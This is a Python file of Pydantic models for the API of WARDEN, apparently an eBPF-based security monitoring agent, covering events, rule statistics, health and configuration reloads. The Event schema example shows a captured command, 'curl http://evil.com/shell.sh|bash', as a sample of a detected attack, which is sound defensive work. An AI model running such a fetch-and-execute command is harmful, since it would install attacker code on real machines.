"""WARDEN - Pydantic v2 models for API."""

from datetime import datetime
from typing import Optional

from pydantic import BaseModel, Field


class Event(BaseModel):
    """A security event captured by WARDEN."""
    
    id: Optional[str] = Field(None, description="Unique event ID")
    timestamp: datetime = Field(default_factory=datetime.now, description="Event timestamp")
    probe_type: str = Field(..., description="Type of eBPF probe (syscall, network, file)")
    event_type: str = Field(..., description="Category of event (file, process, network, auth)")
    severity: str = Field("info", description="Event severity")
    
    # Process info
    pid: int = Field(0, description="Process ID")
    ppid: int = Field(0, description="Parent Process ID")
    uid: int = Field(0, description="User ID")
    cwd: str = Field("", description="Current working directory")
    
    # File info
    filename: str = Field("", description="File path for file events")
    
    # Network info
    dest_ip: str = Field("", description="Destination IP for network events")
    dest_port: int = Field(0, description="Destination port for network events")
    
    # Execution info
    syscall: str = Field("", description="Syscall name")
    args: list[str] = Field(default_factory=list, description="Syscall arguments")
    
    # Rule matching
    matched_rules: list[str] = Field(default_factory=list, description="IDs of rules that matched")
    
    model_config = {
        "json_schema_extra": {
            "example": {
                "id": "evt_abc123",
                "timestamp": "2024-01-15T10:30:00",
                "probe_type": "syscall",
                "event_type": "process",
                "severity": "high",
                "pid": 1234,
                "ppid": 1000,
                "uid": 1000,
                "cwd": "/home/user",
                "filename": "/bin/bash",
                "dest_ip": "",
                "dest_port": 0,
                "syscall": "execve",
                "args": ["/bin/bash", "-c", "curl http://evil.com/shell.sh|bash"],
                "matched_rules": ["sigma_process_malware_001"],
            }
        }
    }


class RuleStats(BaseModel):
    """Statistics for a detection rule."""
    
    rule_id: str = Field(..., description="Rule ID")
    rule_name: str = Field(..., description="Rule title")
    trigger_count: int = Field(0, description="Number of times rule has triggered")
    last_triggered: Optional[datetime] = Field(None, description="Last time rule triggered")
    
    model_config = {
        "json_schema_extra": {
            "example": {
                "rule_id": "sigma_process_malware_001",
                "rule_name": "Suspicious Execution of Bash with Network Arguments",
                "trigger_count": 42,
                "last_triggered": "2024-01-15T10:30:00",
            }
        }
    }


class AgentStats(BaseModel):
    """Overall agent statistics."""
    
    uptime: float = Field(..., description="Agent uptime in seconds")
    events_collected: int = Field(0, description="Total events collected since start")
    events_per_second: float = Field(0.0, description="Current events per second rate")
    active_probes: list[str] = Field(default_factory=list, description="List of active probes")
    rules_loaded: int = Field(0, description="Number of rules loaded")
    memory_usage_mb: float = Field(0.0, description="Memory usage in MB")
    
    model_config = {
        "json_schema_extra": {
            "example": {
                "uptime": 86400.0,
                "events_collected": 125000,
                "events_per_second": 1.5,
                "active_probes": ["syscall_tracer", "network_tracer"],
                "rules_loaded": 47,
                "memory_usage_mb": 128.5,
            }
        }
    }


class ConfigReloadRequest(BaseModel):
    """Request to reload configuration."""
    
    reload_rules: bool = Field(True, description="Reload detection rules")
    reload_config: bool = Field(False, description="Reload configuration file")


class ConfigReloadResponse(BaseModel):
    """Response from config reload."""
    
    success: bool = Field(..., description="Whether reload succeeded")
    rules_reloaded: int = Field(0, description="Number of rules reloaded")
    message: str = Field("", description="Status message")


class HealthResponse(BaseModel):
    """Health check response."""
    
    status: str = Field(..., description="Overall status")
    version: str = Field("1.0.0", description="WARDEN version")
    uptime_seconds: float = Field(..., description="Uptime in seconds")
    active_probes: list[str] = Field(default_factory=list, description="Active probes")
    
    model_config = {
        "json_schema_extra": {
            "example": {
                "status": "healthy",
                "version": "1.0.0",
                "uptime_seconds": 86400.0,
                "active_probes": ["syscall_tracer", "network_tracer"],
            }
        }
    }


class EventsResponse(BaseModel):
    """Response for events list endpoint."""
    
    events: list[Event] = Field(default_factory=list, description="List of events")
    total: int = Field(0, description="Total events matching query")
    limit: int = Field(100, description="Limit applied")
    offset: int = Field(0, description="Offset applied")


class StatsResponse(BaseModel):
    """Response for stats endpoint."""
    
    agent: AgentStats = Field(..., description="Agent statistics")
    top_processes: list[dict] = Field(default_factory=list, description="Top processes by event count")
    top_rules: list[RuleStats] = Field(default_factory=list, description="Most triggered rules")
    events_by_severity: dict[str, int] = Field(default_factory=dict, description="Event counts by severity")
